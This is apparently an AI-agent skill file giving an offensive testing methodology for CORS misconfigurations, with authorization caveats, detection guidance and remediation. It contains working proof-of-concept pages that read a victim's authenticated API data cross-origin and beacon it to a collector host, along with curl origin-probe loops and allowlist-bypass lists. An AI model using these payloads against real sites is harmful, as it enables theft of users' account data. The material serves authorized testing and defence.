---
name: godmode-cors
description: "CORS misconfiguration testing for authorized web/API engagements: detect and exploit reflected/arbitrary origin reflection, null-origin trust (sandboxed iframe), trusted-subdomain and regex/prefix/suffix allowlist flaws, protocol/port-insensitive matching, wildcard+credentials reflection bugs, and the interplay with Access-Control-Allow-Credentials. Covers credentialed cross-origin data theft, chaining a vulnerable or XSS'd subdomain, CORS-assisted CSRF, Private Network Access / DNS-rebinding to internal services, and the limits SameSite-Lax defaults impose. Load when a response carries Access-Control-Allow-Origin, when an API is read cross-origin with credentials, or when triaging a suspected CORS flaw. Companion arsenal.md (origin-probe + PoC set) and bypasses.md (comparator-flaw tree)."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API (cross-origin)"
severity: high
difficulty: intermediate
triggers:
  - "cors"
  - "cors misconfiguration"
  - "access-control-allow-origin"
  - "cross origin"
  - "acao reflection"
  - "null origin"
  - "cors bypass"
tags:
  - cors
  - web
  - client-side
  - same-origin-policy
  - data-theft
mitre:
  - T1190
cwe:
  - CWE-942
  - CWE-346
owasp:
  - "A05:2021"
  - "A02:2025"
  - "WSTG-CLNT-07"
tools:
  - burp-suite
  - corsy
  - caido
  - curl
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-csrf
  - godmode-xss
  - godmode-ssrf
  - godmode-open-redirect
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Cross-origin resource sharing (CORS)"
    url: "https://portswigger.net/web-security/cors"
    kind: docs
  - title: "PortSwigger Research — Exploiting CORS misconfigurations for Bitcoins and bounties"
    url: "https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties"
    date: "2016-10"
    kind: research
  - title: "OWASP WSTG — Testing Cross Origin Resource Sharing (WSTG-CLNT-07)"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/07-Testing_Cross_Origin_Resource_Sharing"
    kind: standard
  - title: "Intigriti — CORS: a complete guide to exploiting advanced CORS misconfiguration vulnerabilities"
    url: "https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-cors-misconfiguration-vulnerabilities"
    date: "2025-05"
    kind: blog
  - title: "HackTricks — CORS - Misconfigurations & Bypass"
    url: "https://book.hacktricks.xyz/pentesting-web/cors-bypass"
    kind: research
  - title: "GitHub Security — Localhost dangers: CORS and DNS rebinding"
    url: "https://github.blog/security/application-security/localhost-dangers-cors-and-dns-rebinding/"
    kind: blog
  - title: "MDN — Cross-Origin Resource Sharing (CORS)"
    url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS"
    kind: docs
  - title: "NVD — CVE-2025-53092 (Strapi CORS origin reflection)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-53092"
    date: "2025-10"
    kind: cve
  - title: "NVD — CVE-2025-62523 (PILOS origin reflection with ACAC:true)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-62523"
    date: "2025-10"
    kind: cve
  - title: "Fetch Standard — CORS protocol and credentials mode"
    url: "https://fetch.spec.whatwg.org/#http-cors-protocol"
    kind: standard
  - title: "Starlette — CORSMiddleware source (origin mirroring with allow_credentials)"
    url: "https://github.com/encode/starlette/blob/master/starlette/middleware/cors.py"
    kind: tool
  - title: "MDN — Third-party cookies"
    url: "https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Third-party_cookies"
    kind: docs
---

# CORS Misconfiguration — Offensive Testing Methodology

The Same-Origin Policy stops one origin from reading another's authenticated responses. CORS is the controlled exception — and when its allowlist is implemented wrong, an attacker's page can read a victim's authenticated data straight out of the target API. The decisive detail is almost always the combination `Access-Control-Allow-Origin` (ACAO) **reflecting an attacker-controlled origin** *together with* `Access-Control-Allow-Credentials: true` (ACAC). Without credentials echoed, most CORS "misconfigs" are low impact; with them, it's cross-origin account data theft.

> **Authorization:** A working CORS PoC exfiltrates a victim's authenticated data to an attacker origin. Test only within written scope, use test accounts you own, exfiltrate only to infrastructure you control, and pull the minimum data needed to prove impact. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find endpoints that return sensitive data** to an authenticated user (profile, API keys, tokens, messages, PII) — these are the targets worth a CORS read.
2. **Send an `Origin` header** on each and inspect the response's ACAO/ACAC. Automate the origin permutations.
3. **Classify the misconfig** (reflected arbitrary origin, null, prefix/suffix/regex flaw, trusted subdomain, protocol/port gap).
4. **Confirm credentials are reflected** (`ACAC: true`) — this is what makes it serious for cookie-auth APIs.
5. **Build a PoC page** on an origin you control (or the class-specific vector, e.g. a `null`-origin sandboxed iframe, or an XSS'd subdomain) that reads the response and exfiltrates it.
6. **Prove impact** with a single safe read, then write it up with remediation.

---

## Reconnaissance & Surface Mapping

```bash
# Probe ACAO/ACAC reflection by varying the Origin. Watch the response headers only.
curl -sD - -o /dev/null https://api.target.example/me \
  -H 'Origin: https://evil.test' -H 'Cookie: session=<test-session>'

# Interesting response headers:
#   Access-Control-Allow-Origin: https://evil.test     <- arbitrary reflection (bad)
#   Access-Control-Allow-Credentials: true             <- + credentials = exploitable
```

Origin permutations to try (each tells you a different flaw class):

```text
Origin: https://evil.test                      -> arbitrary reflection
Origin: null                                   -> null trusted
Origin: https://target.example.evil.test       -> prefix/contains flaw: startsWith("https://target.example") or contains()
Origin: https://eviltarget.example             -> suffix flaw: endsWith("target.example") with no leading dot
Origin: https://sub.target.example             -> any-subdomain trust (then find/plant XSS there)
Origin: http://target.example                  -> protocol downgrade accepted (http vs https)
Origin: https://target.example:1337            -> port-insensitive matching
Origin: https://nottarget.example              -> suffix/unanchored check (same class as eviltarget.example)
Origin: https://targetxexample.evil.test       -> unescaped dot in an unanchored regex (target.example)
```

Automate with Burp (match/replace the Origin + Logger) or a dedicated scanner:

```bash
corsy -u https://api.target.example/me --headers "Cookie: session=<test-session>"
```

---

## Detection & Triage

Decision tree from the observed ACAO/ACAC pair:

```text
Does the response echo YOUR Origin in Access-Control-Allow-Origin?
├─ YES
│   ├─ Access-Control-Allow-Credentials: true?
│   │   ├─ YES -> HIGH: credentialed cross-origin read of the victim's data. Exploit.
│   │   └─ NO  -> LOW/INFO: you can read only unauthenticated responses; impact is limited
│   │            unless the endpoint leaks secrets without auth (API keys in a public response).
│   └─ note: ACAO: *  with ACAC: true is INVALID -> browsers refuse it; wildcard can't carry creds
├─ NO, but ACAO is a fixed value (e.g. the real site) -> not reflecting; test null/subdomain/regex
└─ NO ACAO at all -> no CORS exposure on this endpoint
```

Key invariant to remember: a browser will **not** use `Access-Control-Allow-Origin: *` together with credentials. To steal credentialed data the server must *reflect a specific origin* (yours) AND send `ACAC: true`. That's why arbitrary-origin reflection is the crown-jewel finding.

### Null-origin check

```bash
curl -sD - -o /dev/null https://api.target.example/me \
  -H 'Origin: null' -H 'Cookie: session=<test-session>'
# ACAO: null + ACAC: true  ->  exploitable from a sandboxed iframe (which sends Origin: null)
```

### Regex/allowlist flaw triage

```text
Accepts https://eviltarget.example      -> endsWith("target.example") (suffix check without a leading dot)
Accepts https://target.example.evil.test-> startsWith("https://target.example") (prefix) or contains("target.example")
Accepts https://nottarget.example       -> suffix check or regex "target\.example" without a leading anchor
Accepts https://targetxexample.evil.test-> regex with an unescaped dot and no anchors
Accepts http://target.example           -> protocol not pinned (downgrade)
Accepts https://target.example:1234      -> port stripped before compare
```

Each accepted origin you can *register or control* is a usable exploit origin.

---

## Exploitation

### Arbitrary reflected origin + credentials (the primary case)

Host this on an origin you control and visit it as the logged-in victim test user:

```html
<script>
  // Reads the victim's authenticated API response cross-origin and exfiltrates it.
  fetch('https://api.target.example/me', {credentials: 'include'})
    .then(r => r.text())
    .then(d => {
      // exfiltrate to YOUR collector only
      navigator.sendBeacon('https://collector.your-lab.test/x', d);
    });
</script>
```

The browser allows the read because the server reflected your origin and set `ACAC: true`. `credentials: 'include'` makes it send the victim's cookies.

### Null origin via sandboxed iframe

A sandboxed iframe (without `allow-same-origin`) sends `Origin: null`. If the server trusts `null`:

```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://api.target.example/me', {credentials:'include'})
      .then(r=>r.text())
      .then(d=>parent.postMessage(d,'*'));
  &lt;/script&gt;">
</iframe>
<script>onmessage = e => navigator.sendBeacon('https://collector.your-lab.test/x', e.data);</script>
```

(`data:`/`blob:` documents and some redirects also produce `Origin: null`.)

### Trusted-subdomain chaining

If the server reflects *any* `*.target.example` origin with credentials, you don't control such an origin — but you may be able to run JS on one:

```text
1. Find an XSS (stored/reflected/DOM) or an open subdomain takeover on sub.target.example.
2. From that subdomain context, fetch the sensitive API with credentials:'include'.
3. The API reflects sub.target.example (a trusted subdomain) + ACAC:true -> read succeeds.
4. Exfiltrate from the subdomain JS to your collector.
```

This upgrades a "mild" subdomain XSS into full authenticated-data theft on the main API. See `godmode-xss`.

### Regex/prefix/suffix flaw with a registrable domain

If the check is a prefix (`startsWith`), suffix (`endsWith`) or substring (`contains`) match, register or stand up the matching domain and serve the PoC from it:

```text
startsWith("https://target.example") -> https://target.example.attacker-lab.test  (you own attacker-lab.test)
startsWith("https://target")         -> https://target.attacker-lab.test
endsWith("target.example")           -> https://attackertarget.example (register a name ending in the target's
                                        registrable domain, e.g. attackertarget.com for target.com)
endsWith(".target.example")          -> not registrable; needs a real subdomain (XSS/takeover chain above)
contains("target.example")           -> either of the first and third forms
unescaped-dot regex                  -> https://targetxexample.attacker-lab.test (if also unanchored)
```

Then run the credentialed-fetch PoC from that origin.

### CORS-assisted CSRF / internal pivots

- A permissive credentialed CORS policy lets attacker JS perform *authenticated* requests that a plain form couldn't (custom headers, JSON) and read the result — effectively a stronger CSRF on JSON APIs. Triage overlap with `godmode-csrf`.
- Internal/localhost services with wildcard or reflected CORS can be read by a page on the victim's machine; combined with DNS rebinding this reaches services that assumed "localhost = trusted." See the GitHub Security writeup and `godmode-ssrf`.

---

## Payload Arsenal

Curated origin-probe set and credentialed-read PoCs. The **full set** — every origin permutation keyed to the comparator flaw it detects, `null`/`data:`/`blob:` vectors, subdomain-chain and regex-domain PoCs, preflight-forcing variants, and the DNS-rebinding internal-read scaffold — is in [`arsenal.md`](arsenal.md).

```bash
# Origin-reflection probe matrix (each row targets a different validator flaw):
H='-H Cookie:session=<test>'; U=https://api.target.example/me
for O in https://evil.test null https://target.example.evil.test https://eviltarget.example \
         https://sub.target.example http://target.example https://target.example:1337 \
         https://nottarget.example https://targetxexample.evil.test; do
  echo "== $O"; curl -sD - -o /dev/null $U -H "Origin: $O" $H | grep -i 'access-control-allow'
done
# Win condition: ACAO echoes YOUR controllable origin AND ACAC: true
```

```html
<!-- 1. Arbitrary reflected origin + credentials: read victim data cross-origin -->
<script>
fetch('https://api.target.example/me',{credentials:'include'})
  .then(r=>r.text()).then(d=>navigator.sendBeacon('https://collector.your-lab.test/x',d));
</script>

<!-- 2. null-origin trust via sandboxed iframe (sends Origin: null) -->
<iframe sandbox="allow-scripts" srcdoc="
  &lt;script&gt;fetch('https://api.target.example/me',{credentials:'include'})
    .then(r=>r.text()).then(d=>parent.postMessage(d,'*'));&lt;/script&gt;"></iframe>
<script>onmessage=e=>navigator.sendBeacon('https://collector.your-lab.test/x',e.data);</script>
```

```text
# 3. Registrable-domain PoCs by comparator flaw (host the fetch PoC on the matching origin):
startsWith/contains            -> https://target.example.attacker-lab.test
startsWith("https://target")   -> https://target.attacker-lab.test
endsWith("target.example")     -> https://attackertarget.example (registrable look-alike)
unescaped-dot regex target.ex  -> https://targetxexample.attacker-lab.test
any *.target.example trusted   -> chain subdomain XSS/takeover (see arsenal.md / godmode-xss)
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2016 (still prevalent) | **Arbitrary origin reflection + `ACAC: true`** → credentialed cross-origin data theft | APIs that echo `Origin` into ACAO with credentials | PortSwigger "Bitcoins and bounties" research |
| ongoing | **Null-origin trust** exploited from a sandboxed iframe / `data:`/`blob:` document | Servers allowlisting the literal `null` | HackTricks CORS; PortSwigger |
| ongoing | **Prefix/suffix/unanchored-regex allowlist flaws** — register/host a matching domain | Hand-rolled origin validation | Intigriti CORS guide (2025) |
| ongoing | **Trusted-subdomain chaining** — subdomain XSS/takeover → read main API with creds | Any-subdomain allowlists | PortSwigger; Intigriti |
| ongoing | **Impact context: cookies are the deciding factor.** A cross-site `fetch(..., {credentials:'include'})` only carries cookies marked `SameSite=None; Secure`, and Safari and Firefox block or partition third-party cookies by default. Same-site origins (a trusted subdomain you chain) still get `Lax`/`Strict` cookies. Bearer tokens in an `Authorization` header are **not** attached by the browser, so a reflected origin alone does not expose a token-auth API; HTTP Basic/NTLM/Negotiate and TLS client certificates are browser-managed credentials and are sent | Modern browsers | Fetch Standard (credentials mode); MDN third-party cookies; verify per target |
| 2025 | **CVE-2025-53092** — Strapi (< 5.20.0) default CORS middleware reflects the `Origin` header without validation → sensitive data exposure; fix = explicit origin allowlist | Strapi CMS APIs | NVD/vendor advisory (verify version) |
| 2025 | **CVE-2025-62523** — PILOS (< 4.8.0) reflects `Origin` while `ACAC: true` → credentialed cross-origin API read | PILOS | NVD (verify) |
| 2025 | **CVE-2025-51605** — Shopizer 3.2.7 reflects client `Origin` into ACAO with credentials enabled | Shopizer e-commerce | NVD (verify) |
| 2024 | **CVE-2024-8024** — Youdao QAnything 1.4.1 accepts arbitrary `Origin` + returns `ACAC: true` | QAnything | NVD (verify) |
| 2025 | **CVE-2025-25234** — Omnissa UAG CORS bypass lets a network-adjacent actor bypass admin-configured CORS to reach sensitive networks | Omnissa Unified Access Gateway | vendor advisory (verify) |
| recurring | **Framework wildcard+credentials reflection** — e.g. Starlette `CORSMiddleware` with `allow_origins=['*']` + `allow_credentials=True` reflects the request `Origin` (not literal `*`), producing an exploitable credentialed read | FastAPI/Starlette and similar middleware | Documented behaviour, not a CVE: `starlette/middleware/cors.py` mirrors the `Origin` when `"*"` is allowed together with `allow_credentials=True` |

Do not invent CVE numbers; cite the vendor advisory for any product-specific CORS CVE. The 2024–2025 pattern is identical across products: **echoing an arbitrary `Origin` while `Access-Control-Allow-Credentials: true`** — exactly the crown-jewel finding. Confirm the version and advisory before citing.

---

## Bypass Playbook

Origin-validation bypasses, each tied to the comparator flaw it exploits. The **full comparator-flaw tree** — exact string logic (`startsWith`/`endsWith`/`contains`/unanchored-regex/split-on-dot), the test origin that defeats each, preflight pitfalls, and the Private-Network-Access / DNS-rebinding route to internal services — is in [`bypasses.md`](bypasses.md).

```text
# Origin-validation bypasses to try when the obvious reflection is blocked:
- subdomain under an allowed apex you can control/takeover  (any *.target trusted)
- null via sandboxed iframe / data: / blob: when explicit origins are rejected
- protocol downgrade (http://) if only the host is compared
- added port (:1337) if the comparator strips ports
- prefix match:           https://target.example.attacker-lab.test (startsWith/contains)
- shorter prefix:         https://target.attacker-lab.test         (startsWith("https://target"))
- suffix match:           https://attackertarget.example           (endsWith without a leading dot)
- unescaped-dot regex:    https://targetxexample.attacker-lab.test
- unicode/case tricks only if the comparator is case/representation-insensitive (rare; verify)
- for allowlists keyed on a reflected header other than Origin (e.g. Referer), test that header too
```

Always confirm the exact comparison logic empirically — CORS validators differ wildly between frameworks — and test the **preflight (`OPTIONS`)** as well as the actual request, since the server must reflect your origin on both.

---

## Proving Impact (Safe PoC)

- Exfiltrate to **your own collector** only, and pull a **single, verifiable, non-sensitive field** from a *test account you own* (e.g. your test user's email or a benign profile value) rather than dumping other users' PII.
- Capture: the request showing your `Origin`, the response showing `ACAO: <your origin>` + `ACAC: true`, and the exfiltrated value arriving at your collector, with timestamps.
- If the sensitive datum is a long-lived secret (API key, token), note its presence and prove *readability* without transmitting or using the real value beyond the minimum.
- Never host the PoC on target infrastructure and never target real users.

## Detection / Defender View

- **In logs/telemetry:** responses where `Access-Control-Allow-Origin` varies per request (reflection) — especially alongside `Access-Control-Allow-Credentials: true`; requests carrying unusual `Origin` values (`null`, lookalike domains, attacker domains); bursts of credentialed cross-origin reads from one external referrer.
- **Signatures/queries:** alert when ACAO is set to any origin not on a fixed server-side allowlist; alert on `ACAO: null` or `ACAO` reflecting a non-allowlisted value with `ACAC: true`; flag endpoints returning sensitive JSON with permissive CORS.
- **Hunt:** middleware/framework defaults that reflect `Origin`; hand-rolled origin regexes without anchors or escaped dots; `*` ACAO on endpoints that also set cookies; internal services with any CORS headers at all.

## Remediation

- **Use a strict server-side allowlist** of exact, fully-qualified origins (scheme + host + port). Compare with **exact equality**, never `startsWith`/`endsWith`/`contains`/unanchored regex. Echo the request origin only if it is an exact allowlist member.
- **Never combine** `Access-Control-Allow-Credentials: true` with a reflected/arbitrary origin, and never reflect `null`. If credentials aren't needed, don't send ACAC at all.
- **Don't trust `null`** — remove it from any allowlist.
- **Scope subdomain trust narrowly.** "Any `*.target.example`" means one XSS or takeover anywhere breaks the main API; allowlist only the specific subdomains that need access.
- **Add `Vary: Origin`** when reflecting, to prevent cache poisoning of CORS headers.
- **Defence in depth:** don't rely on CORS for authorization — require proper auth and anti-CSRF controls; keep internal/localhost services bound and authenticated (CORS + DNS rebinding reach them otherwise).

## Engagement Cheatsheet

```text
# 1. Pick endpoints returning sensitive authenticated data.
# 2. curl with Origin permutations; read ACAO + ACAC:
#    evil.test | null | target.example.evil.test | eviltarget.example | sub.target.example | http:// | :port
# 3. Reflects your origin + ACAC:true? -> HIGH. Build fetch(credentials:'include') PoC on your origin.
# 4. null trusted? -> sandboxed iframe PoC. Subdomain trusted? -> chain subdomain XSS/takeover.
# 5. Exfil ONE benign field from YOUR test account to YOUR collector; screenshot headers + hit.
# 6. Report with exact-allowlist remediation.
```

## Pitfalls & OPSEC

- **`ACAO: *` cannot carry credentials** — a wildcard with no `ACAC: true` is usually low/no impact. Don't report it as critical without the credentialed-read path.
- **No credentials reflected = limited impact** unless the endpoint leaks secrets even unauthenticated.
- **Check which credentials the browser will attach.** A cross-site credentialed `fetch` sends only `SameSite=None; Secure` cookies (and Safari/Firefox block or partition third-party cookies by default), plus browser-managed HTTP auth (Basic/NTLM/Negotiate) and TLS client certificates. A bearer token kept in JS memory or `localStorage` is **not** sent automatically, so origin reflection on a token-only API is low impact unless you can obtain the token another way. A chained same-site subdomain gets `Lax`/`Strict` cookies too. Test the real auth model in the browser your victim would use.
- **Preflight matters:** non-simple requests trigger an `OPTIONS` preflight; the server must also reflect your origin on the preflight or the real request is blocked — test both.
- **Confirm the comparator empirically** — framework CORS middlewares behave very differently; don't assume a bypass works without the response proving it.
- **Exfiltrate only to your own infrastructure** and only your test data — pulling real users' data is out of scope and harmful.

## Key References

- CWE-942 (permissive cross-domain policy), CWE-346 (origin validation error); OWASP A05:2021 / A02:2025 Security Misconfiguration; WSTG-CLNT-07; ATT&CK T1190.
- PortSwigger Web Security Academy — CORS — https://portswigger.net/web-security/cors
- PortSwigger Research — Exploiting CORS misconfigurations for Bitcoins and bounties — https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties
- OWASP WSTG — Testing CORS — https://owasp.org/www-project-web-security-testing-guide/
- Intigriti — Advanced CORS misconfiguration exploitation (2025) — https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-cors-misconfiguration-vulnerabilities
- HackTricks — CORS misconfigurations & bypass — https://book.hacktricks.xyz/pentesting-web/cors-bypass
- GitHub Security — Localhost dangers: CORS and DNS rebinding — https://github.blog/security/application-security/localhost-dangers-cors-and-dns-rebinding/
- MDN — Cross-Origin Resource Sharing — https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
- Fetch Standard — CORS protocol and credentials — https://fetch.spec.whatwg.org/#http-cors-protocol
- MDN — Third-party cookies — https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Third-party_cookies
- Starlette — CORSMiddleware source — https://github.com/encode/starlette/blob/master/starlette/middleware/cors.py
